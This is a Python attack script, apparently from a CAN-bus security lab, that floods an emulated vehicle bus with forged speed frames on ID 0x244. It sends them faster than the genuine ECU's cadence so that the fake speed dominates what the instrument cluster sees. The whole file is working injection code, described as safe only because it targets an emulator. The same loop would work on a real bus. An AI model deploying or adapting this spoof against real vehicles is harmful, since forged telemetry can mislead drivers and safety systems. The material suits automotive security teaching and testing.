"""attacks/spoof_attack.py -- inject forged telemetry against the emulated ECU.

Because the bus has no message authentication, a spoofed speed frame (ID 0x244)
sent faster than the real ECU's cadence dominates what any listener sees. This
is the classic instrument-cluster spoof, demonstrated safely on the emulator.

    python attacks/spoof_attack.py --speed 240 --seconds 2
"""
import argparse, os, struct, sys, time
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from canlab_common import ID_SPEED, open_bus, frame  # noqa: E402


def spoof(fake_speed, seconds):
    bus = open_bus()
    end = time.time() + seconds
    sent = 0
    payload = struct.pack(">H", fake_speed) + b"\x00" * 6
    while time.time() < end:
        bus.send(frame(ID_SPEED, payload))   # forge speed
        sent += 1
        time.sleep(0.01)                      # out-pace the real 20ms cadence
    bus.shutdown()
    print(f"[spoof] injected {sent} forged speed={fake_speed} frames on 0x244")
    return sent


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--speed", type=int, default=240)
    ap.add_argument("--seconds", type=float, default=2)
    a = ap.parse_args()
    spoof(a.speed, a.seconds)
